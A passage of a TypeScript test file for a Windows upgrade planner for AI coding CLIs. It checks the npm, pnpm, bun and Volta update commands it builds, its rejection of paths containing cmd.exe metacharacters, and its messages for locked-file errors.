          "node.exe": systemNode,
        }),
      ),
    ).toMatchObject({
      kind: "anchored",
      command: expect.stringMatching(
        /^"C:\\Program Files\\nodejs\\node\.exe" "C:\\Users\\me\\AppData\\Roaming\\npm\\node_modules\\npm\\bin\\npm-cli\.js" i -g --prefix "C:\\Users\\me\\AppData\\Roaming\\npm" /,
      ),
    });
  });

  it("gives a copyable npm command when no node.exe / npm can be found", () => {
    const install = at(
      `${roaming}\\gemini.cmd`,
      `${roaming}\\node_modules\\@google\\gemini-cli\\dist\\index.js`,
    );
    expect(planUpdate("gemini", install, winContext([]))).toEqual({
      kind: "manual",
      reason: expect.stringContaining("找不到能给它升级的 node.exe 和 npm"),
      reasonText: { key: "agentCli.manual.windowsNoNpm", params: { path: install.path } },
      command: `npm i -g --prefix "${roaming}" @google/gemini-cli@latest`,
    });
    // 有 node.exe 但它旁边没有 npm
    const node = "C:\\tools\\node.exe";
    expect(planUpdate("gemini", install, winContext([node], { "node.exe": node }))).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsNoNpm" },
    });
  });

  it("won't guess when the shim doesn't point into <prefix>\\node_modules\\<package>", () => {
    const context = winContext([`${nvm}\\node.exe`, npmCli(nvm)]);
    for (const install of [
      // 垫片指向别的包、别的目录，或者没解析出目标
      at(`${nvm}\\codex.cmd`, `${nvm}\\node_modules\\codex-fork\\bin\\codex.js`),
      at(`${nvm}\\codex.cmd`, "D:\\elsewhere\\node_modules\\@openai\\codex\\bin\\codex.js"),
      {
        ...at(`${nvm}\\codex.cmd`, `${nvm}\\node_modules\\@openai\\codex\\x.js`),
        target: undefined,
      },
    ]) {
      expect(planUpdate("codex", { ...install, source: "nvm" }, context)).toMatchObject({
        kind: "manual",
        reasonText: { key: "agentCli.manual.windowsUnknown" },
        command: "codex update",
      });
    }
    // 认不出来源、又没有自带升级命令的：建议 npm，说明是「如果是 npm 装的」
    expect(planUpdate("copilot", at("C:\\tools\\copilot.exe"), context)).toEqual({
      kind: "manual",
      reason: expect.stringContaining("是用 npm 装的话"),
      reasonText: {
        key: "agentCli.manual.windowsUnknownNpm",
        params: { path: "C:\\tools\\copilot.exe" },
      },
      command: "npm i -g @github/copilot@latest",
    });
    // mise 的 shims 目录：垫片不指向 node_modules，不猜
    const mise = `${home}\\AppData\\Local\\mise\\shims\\gemini.exe`;
    expect(planUpdate("gemini", at(mise), context)).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsUnknownNpm" },
    });
  });

  it("lets omp update itself wherever it was installed (its npm package needs bun)", () => {
    const omp = `${nvm}\\omp.cmd`;
    const install = at(omp, `${nvm}\\node_modules\\@oh-my-pi\\pi-coding-agent\\dist\\cli.js`);
    expect(planUpdate("omp", install, winContext([`${nvm}\\node.exe`, npmCli(nvm)]))).toEqual({
      kind: "anchored",
      command: `"${omp}" update`,
    });
    const bunOmp = `${home}\\.bun\\bin\\omp.exe`;
    expect(planUpdate("omp", at(bunOmp), winContext([`${home}\\.bun\\bin\\bun.exe`]))).toEqual({
      kind: "anchored",
      command: `"${bunOmp}" update`,
    });
  });

  it("anchors pnpm and bun globals to the pnpm / bun.exe next to the shim", () => {
    const pnpmHome = `${home}\\AppData\\Local\\pnpm`;
    const codex = at(
      `${pnpmHome}\\codex.cmd`,
      `${pnpmHome}\\global\\5\\node_modules\\@openai\\codex\\bin\\codex.js`,
    );
    expect(planUpdate("codex", codex, winContext([`${pnpmHome}\\pnpm.exe`]))).toEqual({
      kind: "anchored",
      command: `"${pnpmHome}\\pnpm.exe" add -g @openai/codex@latest`,
    });
    expect(planUpdate("codex", codex, winContext([]))).toEqual({
      kind: "manual",
      reason: expect.any(String),
      reasonText: {
        key: "agentCli.manual.noManager",
        params: { path: codex.path, manager: "pnpm" },
      },
      command: "pnpm add -g @openai/codex@latest",
    });
    // 垫片指到 pnpm 目录外：不是这个 pnpm 管的
    expect(
      planUpdate(
        "codex",
        { ...codex, target: "D:\\other\\node_modules\\@openai\\codex\\bin\\codex.js" },
        winContext([`${pnpmHome}\\pnpm.exe`]),
      ),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.windowsUnknown" } });

    const bunBin = `${home}\\.bun\\bin`;
    expect(
      planUpdate("gemini", at(`${bunBin}\\gemini.exe`), winContext([`${bunBin}\\bun.exe`])),
    ).toEqual({
      kind: "anchored",
      command: `"${bunBin}\\bun.exe" add -g @google/gemini-cli@latest`,
    });
    expect(planUpdate("gemini", at(`${bunBin}\\gemini.exe`), winContext([]))).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.noManager", params: { manager: "bun" } },
      command: "bun add -g @google/gemini-cli@latest",
    });
  });

  it("anchors Volta shims to volta.exe only when they sit in a Volta\\bin directory", () => {
    const shim = `${home}\\AppData\\Local\\Volta\\bin\\claude.exe`;
    const volta = "C:\\Program Files\\Volta\\volta.exe";
    expect(planUpdate("claude", at(shim), winContext([], { "volta.exe": volta }))).toEqual({
      kind: "anchored",
      command: `"${volta}" install @anthropic-ai/claude-code`,
    });
    expect(planUpdate("claude", at(shim), winContext([]))).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.noManager", params: { manager: "volta" } },
      command: "volta install @anthropic-ai/claude-code",
    });
    const odd = `${home}\\volta\\tools\\claude.exe`;
    expect(at(odd).source).toBe("volta");
    expect(planUpdate("claude", at(odd), winContext([], { "volta.exe": volta }))).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.noManager" },
    });
  });

  it("refuses paths cmd.exe would rewrite and never puts them into a command", () => {
    const context = winContext([`C:\\100%\\node.exe`, npmCli("C:\\100%")]);
    for (const bad of ["C:\\100%\\codex.cmd", "C:\\a!b\\codex.cmd", 'C:\\a"b\\codex.cmd']) {
      const plan = planUpdate(
        "codex",
        at(bad, `${bad}\\..\\node_modules\\@openai\\codex\\x.js`),
        context,
      );
      expect(plan).toMatchObject({
        kind: "manual",
        reasonText: { key: "agentCli.manual.windowsUnsafePath" },
        command: "codex update",
      });
    }
    // 垫片本身没问题，但要用的 node.exe 在不安全的路径里：不拼，退回手动
    const install = at(
      `${roaming}\\codex.cmd`,
      `${roaming}\\node_modules\\@openai\\codex\\bin\\codex.js`,
    );
    expect(
      planUpdate(
        "codex",
        install,
        winContext([`C:\\100%\\node.exe`, npmCli("C:\\100%")], {
          "node.exe": "C:\\100%\\node.exe",
        }),
      ),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.windowsNoNpm" } });
    // 相对路径、盘符后面没有斜杠的：认不出
    expect(planUpdate("claude", at("claude.exe"), winContext([]))).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsUnknown" },
    });
  });

  it("only accepts drive or UNC absolute paths without cmd metacharacters or a trailing slash", () => {
    expect(safeWindowsPath("C:\\Program Files (x86)\\nodejs\\node.exe")).toBe(true);
    expect(safeWindowsPath("C:/Users/me/AppData/Roaming/npm")).toBe(true);
    expect(safeWindowsPath("\\\\server\\share\\npm")).toBe(true);
    for (const bad of [
      "C:\\nvm4w\\nodejs\\",
      "C:",
      "\\npm",
      "npm\\x",
      "C:\\a%PATH%b",
      "C:\\a!b",
      "C:\\a^b",
      'C:\\a"b',
      "C:\\a\nb",
    ]) {
      expect(safeWindowsPath(bad), bad).toBe(false);
    }
  });

  it("picks node.exe in the prefix first, then PATH; npm in the prefix first, then the node's own", () => {
    const node = `${nvm}\\node.exe`;
    expect(windowsNpmFor(nvm, winContext([node, npmCli(nvm)]))).toEqual({
      node,
      npmCli: npmCli(nvm),
    });
    expect(windowsNpmFor(roaming, winContext([node, npmCli(nvm)], { "node.exe": node }))).toEqual({
      node,
      npmCli: npmCli(nvm),
    });
    expect(windowsNpmFor(roaming, winContext([]))).toBeUndefined();
  });

  it("explains a Windows upgrade that failed because the CLI's files are in use", () => {
    const busy = [
      "npm error code EBUSY\nnpm error syscall rename\nnpm error EBUSY: resource busy or locked, rename 'C:\\x'",
      "npm error code EPERM\nnpm error Error: EPERM: operation not permitted, rename 'C:\\a' -> 'C:\\b'",
      "npm error Error: EPERM: operation not permitted, unlink 'C:\\x\\claude.exe'",
    ];
    for (const output of busy) {
      expect(exitFailure(output, 1, "win32", "claude")).toEqual({
        key: "error.agentCli.windowsBusy",
        params: { tool: "Claude Code" },
      });
      // 别的平台照旧报退出码
      expect(exitFailure(output, 1, "darwin", "claude")).toMatchObject({
        key: "error.agentCli.exitCode",
      });
    }
    // 权限不够（比如装在 Program Files 里）不算被占用
    expect(
      exitFailure(
        "npm error Error: EPERM: operation not permitted, mkdir 'C:\\x'",
        1,
        "win32",
        "codex",
      ),
    ).toMatchObject({ key: "error.agentCli.exitCode", params: { code: "1" } });
  });
});
